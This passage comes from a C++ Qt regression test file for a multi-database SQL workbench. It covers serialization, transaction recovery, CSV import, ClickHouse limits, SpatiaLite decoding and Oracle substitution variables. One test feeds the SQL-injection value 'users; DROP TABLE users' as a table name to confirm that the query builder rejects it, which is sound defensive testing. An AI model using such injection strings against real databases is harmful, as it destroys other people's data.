    // Regression AR3 & AR4: Template ${param} blocks row count; secrets in settings bundle rejected
    {
        QVERIFY(quesail::buildSafeSelectRowCountSql(
                    quesail::DatabaseKind::MySQL, QStringLiteral("SELECT * FROM orders WHERE tenant = ${tenant}"))
                    .isEmpty());

        ApplicationSettings dst;
        QString err;
        QVERIFY(!importSanitizedSettingsBundle(
                    QByteArray("{\"version\":1,\"apiKey\":\"leaked\"}"), dst, &err));
        QVERIFY(!err.isEmpty());
    }

    // Regression AR8 & AR9: Excessive clipboard payload bytes & privileged ports fail safely
    {
        QVERIFY(!quesail::ui::checkGridCopySelectionBudget(10, 32LL * 1024 * 1024, 100000, 16LL * 1024 * 1024).allowed);
        QVERIFY(!quesail::isSafeSshTunnelLocalPort(22, 3306, QStringLiteral("db.internal")));
    }
}

void WorkbenchRegressionTest::testSprintASFeatures() {
    // AS1: Lossless Date/Time/Timestamp & non-finite Float JSON serialization
    {
        QCOMPARE(quesail::serializeCellToJsonValue(QDate(2026, 7, 1)).toString(), QStringLiteral("2026-07-01"));
        QCOMPARE(quesail::serializeCellToJsonValue(QTime(12, 34, 56, 789)).toString(), QStringLiteral("12:34:56.789"));
        const QDateTime utcDt = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56.789Z"), Qt::ISODateWithMs);
        QCOMPARE(quesail::serializeCellToJsonValue(utcDt).toString(), QStringLiteral("2026-07-01T12:34:56.789Z"));
        QCOMPARE(quesail::serializeCellToJsonValue(std::numeric_limits<double>::quiet_NaN()).toString(),
                 QStringLiteral("NaN"));
        QCOMPARE(quesail::serializeCellToJsonValue(std::numeric_limits<double>::infinity()).toString(),
                 QStringLiteral("Infinity"));
        QCOMPARE(quesail::serializeCellToJsonValue(-std::numeric_limits<double>::infinity()).toString(),
                 QStringLiteral("-Infinity"));
        QCOMPARE(quesail::serializeCellToJsonValue(QVariant::fromValue(9007199254740993LL)).toString(),
                 QStringLiteral("9007199254740993"));
        const QJsonValue exportBigInt = quesail::serializeCellToJsonValue(
            QVariant::fromValue(9007199254740993LL), quesail::DatabaseKind::PostgreSQL, QStringLiteral("BIGINT"), true);
        QVERIFY(exportBigInt.isObject());
        QCOMPARE(exportBigInt.toObject().value(QStringLiteral("integer")).toString(),
                 QStringLiteral("9007199254740993"));
    }

    // AS2 & AS3: Resizable Record Form widths + 100+ digit numeric & ms temporal preservation
    {
        QStandardItemModel model(1, 3);
        model.setHeaderData(0, Qt::Horizontal, QStringLiteral("id"), Qt::UserRole);
        model.setHeaderData(0, Qt::Horizontal, QStringLiteral("bigint"), Qt::UserRole + 2);
        model.setHeaderData(1, Qt::Horizontal, QStringLiteral("big_fact"), Qt::UserRole);
        model.setHeaderData(1, Qt::Horizontal, QStringLiteral("numeric"), Qt::UserRole + 2);
        model.setHeaderData(2, Qt::Horizontal, QStringLiteral("updated_at"), Qt::UserRole);
        model.setHeaderData(2, Qt::Horizontal, QStringLiteral("timestamptz"), Qt::UserRole + 2);

        const QString bigNumeric = QString(160, QLatin1Char('9'));
        const QDateTime dtMs = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56.321Z"), Qt::ISODateWithMs);
        model.setData(model.index(0, 0), QVariant::fromValue(42LL), Qt::UserRole);
        model.setData(model.index(0, 1), bigNumeric, Qt::UserRole);
        model.setData(model.index(0, 1), bigNumeric.left(64) + QStringLiteral("..."), Qt::DisplayRole);
        model.setData(model.index(0, 2), dtMs, Qt::UserRole);

        const auto fields = quesail::ui::extractRecordFormFields(&model, 0);
        QCOMPARE(fields.size(), 3);
        QCOMPARE(fields.at(1).rawText, bigNumeric);
        QCOMPARE(fields.at(1).rawCharLength, 160);
        QVERIFY(!fields.at(1).summaryTruncated);
        QCOMPARE(fields.at(2).rawText, QStringLiteral("2026-07-01T12:34:56.321Z"));

        const auto noComments = quesail::ui::computeRecordFormColumnWidths(fields, 500);
        QVERIFY(noComments.nameWidth >= 110);
        QCOMPARE(noComments.commentWidth, 0);
        QVERIFY(noComments.summaryWidth >= 140);

        auto withComments = fields;
        withComments[0].comment = QStringLiteral("Primary identifier");
        const auto hasComments = quesail::ui::computeRecordFormColumnWidths(withComments, 500);
        QVERIFY(hasComments.nameWidth >= 110);
        QVERIFY(hasComments.commentWidth >= 80);

        quesail::ui::RecordFormField longField;
        longField.rawText = QString(300, QLatin1Char('a'));
        const QString summary = quesail::ui::formatRecordFormSummaryValue(longField, 240);
        QVERIFY(summary.endsWith(QStringLiteral("（共 300 字符）")));
    }

    // AS4: Aborted-transaction detection without double-retrying failing statement
    {
        const auto pgAbort = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("25P02"),
            QStringLiteral("ERROR: current transaction is aborted, commands ignored until end of transaction block"));
        QVERIFY(pgAbort.transactionAborted);
        QVERIFY(pgAbort.requiresRollback);
        QVERIFY(!pgAbort.shouldRetryStatement);
        QCOMPARE(pgAbort.recoverySql, QStringLiteral("ROLLBACK;"));

        const auto mssqlAbort = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::SQLServer,
            QStringLiteral("3930"),
            QStringLiteral("The current transaction cannot be committed and cannot support operations that write to the log file."));
        QVERIFY(mssqlAbort.transactionAborted);
        QVERIFY(mssqlAbort.requiresRollback);
        QVERIFY(!mssqlAbort.shouldRetryStatement);
        QCOMPARE(mssqlAbort.recoverySql, QStringLiteral("ROLLBACK TRANSACTION;"));

        const auto syntaxErr = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("42601"),
            QStringLiteral("ERROR: syntax error at or near \"FROM\""));
        QVERIFY(!syntaxErr.transactionAborted);
        QVERIFY(!syntaxErr.requiresRollback);
        QVERIFY(!syntaxErr.shouldRetryStatement);
    }

    // AS5: Custom table name + schema-inferred CREATE TABLE DDL on CSV import
    {
        const QList<QStringList> sampleRows = {
            {QStringLiteral("1001"), QStringLiteral("true"), QStringLiteral("98.5"), QStringLiteral("2026-07-01"), QStringLiteral("Alice")},
            {QStringLiteral("1002"), QStringLiteral("false"), QStringLiteral("42.0"), QStringLiteral("2026-07-02"), QStringLiteral("Bob")},
        };
        const auto plan = ImportWizardDialog::planCsvNewTableImport(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("analytics"),
            QStringLiteral("/tmp/raw_export.csv"),
            QStringLiteral("custom_orders"),
            {QStringLiteral("id"), QStringLiteral("active"), QStringLiteral("amount"), QStringLiteral("order_date"), QStringLiteral("id")},
            sampleRows);
        QVERIFY(plan.valid);
        QCOMPARE(plan.tableName, QStringLiteral("custom_orders"));
        QCOMPARE(plan.columnNames, (QStringList{QStringLiteral("id"), QStringLiteral("active"), QStringLiteral("amount"),
                                                QStringLiteral("order_date"), QStringLiteral("id_2")}));
        QCOMPARE(plan.columnTypes, (QStringList{QStringLiteral("BIGINT"), QStringLiteral("BOOLEAN"),
                                                QStringLiteral("DOUBLE PRECISION"), QStringLiteral("DATE"), QStringLiteral("TEXT")}));
        QVERIFY(plan.createTableSql.contains(QStringLiteral("CREATE TABLE \"analytics\".\"custom_orders\"")));
    }

    // AS6a: One-click database bootstrap plan from SQL script
    {
        const auto sqlitePlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::SQLite, QStringLiteral("/tmp/sales-2026.sql"));
        QVERIFY(sqlitePlan.valid);
        QCOMPARE(sqlitePlan.databaseName, QStringLiteral("sales_2026"));
        QCOMPARE(sqlitePlan.sqliteFilePath, QStringLiteral("/tmp/sales_2026.db"));
        QVERIFY(sqlitePlan.createDatabaseSql.isEmpty());

        const auto pgPlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("/tmp/sales-2026.sql"), QStringLiteral("analytics_db"));
        QVERIFY(pgPlan.valid);
        QCOMPARE(pgPlan.databaseName, QStringLiteral("analytics_db"));
        QCOMPARE(pgPlan.createDatabaseSql, QStringLiteral("CREATE DATABASE \"analytics_db\";"));

        const auto mysqlPlan = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::MySQL, QStringLiteral("/tmp/sales-2026.sql"));
        QVERIFY(mysqlPlan.valid);
        QCOMPARE(mysqlPlan.createDatabaseSql,
                 QStringLiteral("CREATE DATABASE `sales_2026` CHARACTER SET utf8mb4 COLLATE utf8mb4_unicode_ci;"));
    }

    // AS6b: --region / --endregion comment fold blocks
    {
        const QString sql = QStringLiteral(
            "--region Outer Block\n"
            "SELECT 1;\n"
            "-- #region Inner Block\n"
            "SELECT 2;\n"
            "-- #endregion\n"
            "--endregion\n"
            "/* region BlockStyle */\n"
            "SELECT 3;\n"
            "/* endregion */");
        const auto regions = extractCommentFoldRegions(sql);
        QCOMPARE(regions.size(), 3);
        QCOMPARE(regions.at(0).label, QStringLiteral("Outer Block"));
        QCOMPARE(regions.at(0).startLine, 1);
        QCOMPARE(regions.at(0).endLine, 6);
        QCOMPARE(regions.at(0).depth, 0);
        QCOMPARE(regions.at(1).label, QStringLiteral("Inner Block"));
        QCOMPARE(regions.at(1).startLine, 3);
        QCOMPARE(regions.at(1).endLine, 5);
        QCOMPARE(regions.at(1).depth, 1);
        QCOMPARE(regions.at(2).label, QStringLiteral("BlockStyle"));
        QCOMPARE(regions.at(2).startLine, 7);
        QCOMPARE(regions.at(2).endLine, 9);
        QCOMPARE(regions.at(2).depth, 0);
    }
}

void WorkbenchRegressionTest::testSprintASBugFixesAndRegressions() {
    // Regression AS1: Zero-ms timestamps omit .000; QByteArray copy vs export mode differ cleanly
    {
        const QDateTime noMs = QDateTime::fromString(QStringLiteral("2026-07-01T12:34:56Z"), Qt::ISODate);
        QCOMPARE(quesail::serializeCellToJsonValue(noMs).toString(), QStringLiteral("2026-07-01T12:34:56Z"));
        const QByteArray rawBytes("\xAB\xCD", 2);
        QCOMPARE(quesail::serializeCellToJsonValue(rawBytes, quesail::DatabaseKind::PostgreSQL, {}, false).toString(),
                 QStringLiteral("abcd"));
        const QJsonValue exported = quesail::serializeCellToJsonValue(
            rawBytes, quesail::DatabaseKind::PostgreSQL, QStringLiteral("BYTEA"), true);
        QVERIFY(exported.isObject());
        QCOMPARE(exported.toObject().value(QStringLiteral("base64")).toString(),
                 QString::fromLatin1(rawBytes.toBase64()));
    }

    // Regression AS4: Deadlock / serialization errors do not falsely ask for client retry or manual ROLLBACK
    {
        const auto deadlock = quesail::analyzeTransactionAbortError(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("40P01"),
            QStringLiteral("ERROR: deadlock detected"));
        QVERIFY(deadlock.transactionAborted);
        QVERIFY(!deadlock.requiresRollback);
        QVERIFY(!deadlock.shouldRetryStatement);
    }

    // Regression AS5 & AS6a: Empty headers/target or non-SQL engines fail cleanly without crashing
    {
        const auto badCsv = ImportWizardDialog::planCsvNewTableImport(
            quesail::DatabaseKind::MySQL, QString(), QString(), QString(), {}, {});
        QVERIFY(!badCsv.valid);
        QVERIFY(!badCsv.error.isEmpty());

        const auto badBootstrap = quesail::planSqlFileDatabaseBootstrap(
            quesail::DatabaseKind::Redis, QStringLiteral("/tmp/cache.sql"));
        QVERIFY(!badBootstrap.valid);
        QVERIFY(!badBootstrap.error.isEmpty());
    }

    // Regression AS6b: --region inside SQL string literals and unmatched markers are ignored safely
    {
        const QString sql = QStringLiteral(
            "--endregion stray before open\n"
            "SELECT 'line1\n"
            "--region InsideString\n"
            "--endregion InsideString\n"
            "';\n"
            "--region UnclosedOnly\n"
            "SELECT 1;");
        const auto regions = extractCommentFoldRegions(sql);
        QVERIFY(regions.isEmpty());
    }
}

void WorkbenchRegressionTest::testSprintATFeatures() {
    // AT1: ClickHouse WITH CTE + SELECT fetch-size LIMIT injection
    {
        const auto simple = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT * FROM events WHERE ok = 1;"), 200);
        QVERIFY(simple.limitApplied);
        QCOMPARE(simple.sql, QStringLiteral("SELECT * FROM events WHERE ok = 1 LIMIT 200;"));

        const auto cte = quesail::applyClickHouseFetchLimit(
            QStringLiteral("WITH 1 AS ddd SELECT * FROM some.table WHERE TRUE FORMAT JSONEachRow;"), 200);
        QVERIFY(cte.limitApplied);
        QCOMPARE(cte.sql,
                 QStringLiteral("WITH 1 AS ddd SELECT * FROM some.table WHERE TRUE LIMIT 200 FORMAT JSONEachRow;"));

        const auto withSettings = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT id FROM metrics SETTINGS max_threads = 4"), 50);
        QVERIFY(withSettings.limitApplied);
        QCOMPARE(withSettings.sql,
                 QStringLiteral("SELECT id FROM metrics LIMIT 50 SETTINGS max_threads = 4"));
    }

    // AT2: SpatiaLite binary BLOB geometry header + Point/Polygon decode
    {
        auto appendU32 = [](QByteArray& out, quint32 v, bool le) {
            const quint32 enc = le ? qToLittleEndian(v) : qToBigEndian(v);
            out.append(reinterpret_cast<const char*>(&enc), sizeof(enc));
        };
        auto appendF64 = [](QByteArray& out, double d, bool le) {
            quint64 raw = 0;
            std::memcpy(&raw, &d, sizeof(raw));
            raw = le ? qToLittleEndian(raw) : qToBigEndian(raw);
            out.append(reinterpret_cast<const char*>(&raw), sizeof(raw));
        };

        QByteArray ptBlob;
        ptBlob.append(char(0x00));
        ptBlob.append(char(0x01)); // Little endian
        appendU32(ptBlob, 4326, true);
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
        ptBlob.append(char(0x7C));
        appendU32(ptBlob, 1, true); // POINT XY
        appendF64(ptBlob, 12.5, true);
        appendF64(ptBlob, 34.25, true);
        ptBlob.append(char(0xFE));

        const auto pt = quesail::decodeSpatiaLiteBlobGeometry(ptBlob);
        QVERIFY(pt.valid);
        QCOMPARE(pt.srid, 4326);
        QCOMPARE(pt.geometryType, QStringLiteral("POINT"));
        QCOMPARE(pt.minX, 12.5);
        QCOMPARE(pt.minY, 34.25);
        QCOMPARE(pt.wktPreview, QStringLiteral("SRID=4326; POINT (12.5 34.25)"));
    }

    {
        auto appendU32 = [](QByteArray& out, quint32 v, bool le) {
            const quint32 enc = le ? qToLittleEndian(v) : qToBigEndian(v);
            out.append(reinterpret_cast<const char*>(&enc), sizeof(enc));
        };
        auto appendF64 = [](QByteArray& out, double d, bool le) {
            quint64 raw = 0;
            std::memcpy(&raw, &d, sizeof(raw));
            raw = le ? qToLittleEndian(raw) : qToBigEndian(raw);
            out.append(reinterpret_cast<const char*>(&raw), sizeof(raw));
        };

        QByteArray polyBlob;
        polyBlob.append(char(0x00));
        polyBlob.append(char(0x00)); // Big endian
        appendU32(polyBlob, 3857, false);
        appendF64(polyBlob, 1.0, false);
        appendF64(polyBlob, 2.0, false);
        appendF64(polyBlob, 3.0, false);
        appendF64(polyBlob, 4.0, false);
        polyBlob.append(char(0x7C));
        appendU32(polyBlob, 3, false); // POLYGON
        appendU32(polyBlob, 1, false); // ring count payload
        polyBlob.append(char(0xFE));

        const auto poly = quesail::decodeSpatiaLiteBlobGeometry(polyBlob);
        QVERIFY(poly.valid);
        QCOMPARE(poly.srid, 3857);
        QCOMPARE(poly.geometryType, QStringLiteral("POLYGON"));
        QCOMPARE(poly.wktPreview, QStringLiteral("SRID=3857; POLYGON [BBOX(1 2, 3 4)]"));
    }

    // AT3: Dialect-aware quick table query shortcuts
    {
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::PostgreSQL,
                     QStringLiteral("store.subscription_event_types"),
                     quesail::TableQuickQueryKind::SelectTopRows, 100),
                 QStringLiteral("SELECT * FROM \"store\".\"subscription_event_types\" LIMIT 100;"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::SQLServer,
                     QStringLiteral("dbo.Orders"),
                     quesail::TableQuickQueryKind::SelectTopRows, 50),
                 QStringLiteral("SELECT TOP (50) * FROM [dbo].[Orders];"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::Oracle,
                     QStringLiteral("HR.EMPLOYEES"),
                     quesail::TableQuickQueryKind::SelectTopRows, 25),
                 QStringLiteral("SELECT * FROM \"HR\".\"EMPLOYEES\" FETCH FIRST 25 ROWS ONLY;"));
        QCOMPARE(quesail::buildTableQuickQuerySql(
                     quesail::DatabaseKind::MySQL,
                     QStringLiteral("orders"),
                     quesail::TableQuickQueryKind::CountRows),
                 QStringLiteral("SELECT COUNT(*) AS row_count FROM `orders`;"));
    }

    // AT4: Oracle SQL*Plus &var / &&var substitution inside quotes and with trailing dot
    {
        const QString sql = QStringLiteral(
            "-- &commented_var\n"
            "SELECT * FROM &prefix._orders WHERE employee = '&Employee_name' AND dept = &&dept_id;");
        const auto scan = quesail::extractOracleSubstitutionVariables(sql);
        QVERIFY(!scan.defineDisabled);
        QCOMPARE(scan.variableNames,
                 (QStringList{QStringLiteral("prefix"), QStringLiteral("Employee_name"), QStringLiteral("dept_id")}));

        const QHash<QString, QString> vals{
            {QStringLiteral("prefix"), QStringLiteral("sales")},
            {QStringLiteral("employee_name"), QStringLiteral("Alice")},
            {QStringLiteral("dept_id"), QStringLiteral("42")},
        };
        const QString expanded = quesail::expandOracleSubstitutionVariables(sql, vals);
        QVERIFY(expanded.contains(QStringLiteral("-- &commented_var")));
        QVERIFY(expanded.contains(QStringLiteral("FROM sales_orders")));
        QVERIFY(expanded.contains(QStringLiteral("WHERE employee = 'Alice'")));
        QVERIFY(expanded.contains(QStringLiteral("AND dept = 42;")));
    }

    // AT5: Newline auto-indentation configuration helper
    {
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    SELECT 1"), true, false), QStringLiteral("    "));
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    "), true, false), QString());
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    "), true, true), QStringLiteral("    "));
        QCOMPARE(computeNextLineIndentation(QStringLiteral("    SELECT 1"), false, false), QString());
    }

    // AT6: Per-database separate connection requirement & Azure SQL 40508 detection
    {
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(quesail::DatabaseKind::PostgreSQL));
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("contoso.database.windows.net")));
        QVERIFY(quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("contoso.database.chinacloudapi.cn")));
        QVERIFY(!quesail::requiresSeparateConnectionPerDatabase(
            quesail::DatabaseKind::SQLServer, QStringLiteral("10.0.0.15")));
        QVERIFY(!quesail::requiresSeparateConnectionPerDatabase(quesail::DatabaseKind::MySQL));
        QVERIFY(quesail::isAzureSqlUseDatabaseUnsupportedError(
            QStringLiteral("Msg 40508, Level 16: USE statement is not supported to switch between databases.")));
    }
}

void WorkbenchRegressionTest::testSprintATBugFixesAndRegressions() {
    // Regression AT1: Existing top-level LIMIT, inner CTE LIMIT, and DML/multi-statement handling
    {
        const auto alreadyLimited = quesail::applyClickHouseFetchLimit(
            QStringLiteral("SELECT * FROM t LIMIT 10"), 200);
        QVERIFY(!alreadyLimited.limitApplied);
        QCOMPARE(alreadyLimited.sql, QStringLiteral("SELECT * FROM t LIMIT 10"));

        const auto innerCteLimit = quesail::applyClickHouseFetchLimit(
            QStringLiteral("WITH c AS (SELECT * FROM t LIMIT 5) SELECT * FROM c"), 200);
        QVERIFY(innerCteLimit.limitApplied);
        QCOMPARE(innerCteLimit.sql,
                 QStringLiteral("WITH c AS (SELECT * FROM t LIMIT 5) SELECT * FROM c LIMIT 200"));

        const auto insertStmt = quesail::applyClickHouseFetchLimit(
            QStringLiteral("INSERT INTO t VALUES (1)"), 200);
        QVERIFY(!insertStmt.limitApplied);
    }

    // Regression AT2: Truncated or corrupted SpatiaLite BLOBs fail safely
    {
        QVERIFY(!quesail::decodeSpatiaLiteBlobGeometry(QByteArray(10, '\x00')).valid);
        QByteArray badEnd(50, '\x01');
        badEnd[0] = char(0x00);
        badEnd[38] = char(0x7C);
        badEnd[49] = char(0xFF); // wrong terminator (not 0xFE)
        QVERIFY(!quesail::decodeSpatiaLiteBlobGeometry(badEnd).valid);
    }

    // Regression AT3: Table quick query rejects injection / excessive segments
    {
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("users; DROP TABLE users"))
                    .isEmpty());
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::PostgreSQL, QStringLiteral("a.b.c.d"))
                    .isEmpty());
        QVERIFY(quesail::buildTableQuickQuerySql(
                    quesail::DatabaseKind::SQLServer, QStringLiteral("[dbo"))
                    .isEmpty());
    }

    // Regression AT4: SET DEFINE OFF disables scanning/expansion; unknown vars remain literal
    {
        const QString disabled = QStringLiteral("SET DEFINE OFF;\nSELECT '&literal_ok' FROM dual;");
        const auto scan = quesail::extractOracleSubstitutionVariables(disabled);
        QVERIFY(scan.defineDisabled);
        QVERIFY(scan.variableNames.isEmpty());
        QCOMPARE(quesail::expandOracleSubstitutionVariables(disabled, {{QStringLiteral("literal_ok"), QStringLiteral("X")}}),
                 disabled);

        const QString kept = quesail::expandOracleSubstitutionVariables(
            QStringLiteral("SELECT '&unknown_var' FROM dual"), {{QStringLiteral("other"), QStringLiteral("1")}});
        QCOMPARE(kept, QStringLiteral("SELECT '&unknown_var' FROM dual"));
    }
}

void WorkbenchRegressionTest::testSprintAUFeatures() {
    // AU1: Bounded text preview disables word wrap on ultra-long lines and truncates > maxPreviewChars safely
    {
        const QString shortText = QStringLiteral("line 1\nline 2");
        const auto normalPlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(shortText, true);
        QVERIFY(!normalPlan.disableWordWrap);
        QVERIFY(!normalPlan.truncated);
        QCOMPARE(normalPlan.displayText, shortText);

        const QString oneLongLine(10000, QLatin1Char('X'));
        const auto longLinePlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            oneLongLine, true, 256 * 1024, 4096);
        QVERIFY(longLinePlan.disableWordWrap);
        QVERIFY(!longLinePlan.truncated);
        QCOMPARE(longLinePlan.displayText, oneLongLine);

        const QString hugeText(300 * 1024, QLatin1Char('Y'));
        const auto hugePlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            hugeText, true, 256 * 1024, 4096);
        QVERIFY(hugePlan.disableWordWrap);
        QVERIFY(hugePlan.truncated);
        QCOMPARE(hugePlan.originalChars, 300 * 1024);
        QVERIFY(hugePlan.displayText.contains(QStringLiteral("预览已截断")));
    }

    // AU2: PostgreSQL partition-excluding & bounded table catalog SQL
    {
        quesail::PostgresTableListOptions opts;
        opts.excludeChildPartitions = true;
        opts.maxTables = 1000;
        opts.nameFilter = QStringLiteral("orders");
        const QString sql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("public"), opts);
        QVERIFY(sql.contains(QStringLiteral("n.nspname = 'public'")));
        QVERIFY(sql.contains(QStringLiteral("NOT c.relispartition")));
        QVERIFY(sql.contains(QStringLiteral("c.relname ILIKE '%orders%' ESCAPE '\\'")));
        QVERIFY(sql.contains(QStringLiteral("LIMIT 1000;")));

        opts.excludeChildPartitions = false;
        opts.includeForeignTables = false;
        const QString allSql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("sales"), opts);
        QVERIFY(!allSql.contains(QStringLiteral("relispartition")));
        QVERIFY(allSql.contains(QStringLiteral("c.relkind IN ('r', 'p')")));
    }

    // AU3: User-defined SQL macro template expansion
    {
        quesail::SqlMacroContext ctx;
        ctx.selection = QStringLiteral("orders");
        ctx.database = QStringLiteral("app_db");
        ctx.schema = QStringLiteral("public");
        ctx.table = QStringLiteral("users");
        QString err;
        QCOMPARE(quesail::expandSqlMacroTemplate(
                     QStringLiteral("SELECT * FROM ${selection} LIMIT 1000;"), ctx, &err),
                 QStringLiteral("SELECT * FROM orders LIMIT 1000;"));
        QVERIFY(err.isEmpty());
        QCOMPARE(quesail::expandSqlMacroTemplate(
                     QStringLiteral("SELECT * FROM $SELECTION$ -- ${database}.${schema}.${table}"), ctx, &err),
                 QStringLiteral("SELECT * FROM orders -- app_db.public.users"));
    }

    // AU4: External script reload decision policy
    {
        const QByteArray h1("abc123");
        const QByteArray h2("def456");
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h1, true),
                 quesail::ExternalReloadAction::NoChange);
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h2, true),
                 quesail::ExternalReloadAction::AutoReload);
        QCOMPARE(quesail::decideExternalScriptReload(false, false, h1, h2, true),
                 quesail::ExternalReloadAction::PromptConflict);
        QCOMPARE(quesail::decideExternalScriptReload(true, false, h1, h2, false),
                 quesail::ExternalReloadAction::FileRemoved);
    }

    // AU5: Oracle column-name metadata search SQL (11g ROWNUM compatible)
    {
        const QString userSql = quesail::buildOracleColumnMetadataSearchSql(QStringLiteral("tenant_id"));
        QVERIFY(userSql.contains(QStringLiteral("FROM USER_TAB_COLUMNS")));
        QVERIFY(userSql.contains(QStringLiteral("UPPER('%" "tenant\\_id%') ESCAPE '\\'")));
        QVERIFY(userSql.contains(QStringLiteral("WHERE ROWNUM <= 500")));

        const QString allSql = quesail::buildOracleColumnMetadataSearchSql(
            QStringLiteral("email"), QStringLiteral("hr"), false, 200);
        QVERIFY(allSql.contains(QStringLiteral("FROM ALL_TAB_COLUMNS")));
        QVERIFY(allSql.contains(QStringLiteral("owner = UPPER('hr')")));
        QVERIFY(allSql.contains(QStringLiteral("WHERE ROWNUM <= 200")));
    }

    // AU6: formatSqlOnSave & autoReloadExternalScripts settings persistence
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString settingsPath = dir.filePath(QStringLiteral("settings.json"));
        ApplicationSettings src;
        src.formatSqlOnSave = true;
        src.autoReloadExternalScripts = true;
        saveApplicationSettings(settingsPath, src);

        const ApplicationSettings loaded = loadApplicationSettings(settingsPath);
        QVERIFY(loaded.formatSqlOnSave);
        QVERIFY(loaded.autoReloadExternalScripts);

        const QByteArray bundle = exportSanitizedSettingsBundle(src);
        ApplicationSettings dst;
        QString err;
        QVERIFY(importSanitizedSettingsBundle(bundle, dst, &err));
        QVERIFY(dst.formatSqlOnSave);
        QVERIFY(dst.autoReloadExternalScripts);
    }
}

void WorkbenchRegressionTest::testSprintAUBugFixesAndRegressions() {
    // Regression AU1: Non-wrap content modes (JSON/XML/Hex) always disable word wrap
    {
        const auto noWrapPlan = quesail::ui::CellInspectorDrawer::prepareBoundedTextPreview(
            QStringLiteral("{\"a\":1}"), false);
        QVERIFY(noWrapPlan.disableWordWrap);
        QVERIFY(!noWrapPlan.truncated);
    }

    // Regression AU2: Empty schema returns empty SQL; LIKE wildcards are escaped cleanly
    {
        QVERIFY(quesail::buildPostgresTablesCatalogSql(QString()).isEmpty());
        quesail::PostgresTableListOptions opts;
        opts.nameFilter = QStringLiteral("a_b%c");
        const QString sql = quesail::buildPostgresTablesCatalogSql(QStringLiteral("public"), opts);
        QVERIFY(sql.contains(QStringLiteral("ILIKE '%a\\_b\\%c%' ESCAPE '\\'")));
    }

    // Regression AU3: Missing placeholder error & non-recursive macro expansion
    {
        quesail::SqlMacroContext emptySel;
        emptySel.selection = QString();
        emptySel.table = QStringLiteral("users");
        QString err;
        QVERIFY(quesail::expandSqlMacroTemplate(QStringLiteral("SELECT * FROM ${selection}"), emptySel, &err).isEmpty());
        QVERIFY(!err.isEmpty());

        quesail::SqlMacroContext selfRef;
        selfRef.selection = QStringLiteral("${table}");
        selfRef.table = QStringLiteral("should_not_expand");
        QCOMPARE(quesail::expandSqlMacroTemplate(QStringLiteral("SELECT '${selection}'"), selfRef, &err),
                 QStringLiteral("SELECT '${table}'"));
    }

    // Regression AU4: Local unsaved edits NEVER trigger silent AutoReload even when enabled
    {
        const QByteArray h1("111");
        const QByteArray h2("222");
        QCOMPARE(quesail::decideExternalScriptReload(true, true, h1, h2, true),
                 quesail::ExternalReloadAction::PromptConflict);
    }

    // Regression AU5: Empty column pattern rejected; single quotes escaped
    {
        QVERIFY(quesail::buildOracleColumnMetadataSearchSql(QString()).isEmpty());
        const QString quoted = quesail::buildOracleColumnMetadataSearchSql(
            QStringLiteral("o'clock"), QStringLiteral("hr'1"));
        QVERIFY(quoted.contains(QStringLiteral("o''clock")));
        QVERIFY(quoted.contains(QStringLiteral("hr''1")));
    }
}

void WorkbenchRegressionTest::testSprintAVFeatures() {
    // AV1: SQL Server DROP COLUMN drops default constraint first
    {
        const QString dropDef = quesail::buildSqlServerDropDefaultConstraintSql(
            QStringLiteral("[dbo].[orders]"), QStringLiteral("status"));
        QVERIFY(dropDef.contains(QStringLiteral("sys.default_constraints")));
        QVERIFY(dropDef.contains(QStringLiteral("QUOTENAME(@df)")));

        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.schema = QStringLiteral("dbo");
        before.node.object = QStringLiteral("orders");
        quesail::TableColumn cId;
        cId.originalName = cId.name = QStringLiteral("id");
        cId.type = QStringLiteral("int");
        cId.nullable = false;
        cId.primaryKey = 1;
        quesail::TableColumn cStatus;
        cStatus.originalName = cStatus.name = QStringLiteral("status");
        cStatus.type = QStringLiteral("nvarchar(32)");
        cStatus.defaultExpression = QStringLiteral("(N'active')");
        before.columns = {cId, cStatus};

        quesail::TableDefinition after = before;
        after.columns = {cId};
        const QStringList stmts = quesail::tableChangeSql(mssql, before, after);
        QCOMPARE(stmts.size(), 2);
        QVERIFY(stmts.at(0).contains(QStringLiteral("sys.default_constraints")));
        QVERIFY(stmts.at(1).contains(QStringLiteral("ALTER TABLE [dbo].[orders] DROP COLUMN [status]")));
    }

    // AV2: Copy selected grid rows as SQL UPDATE
    {
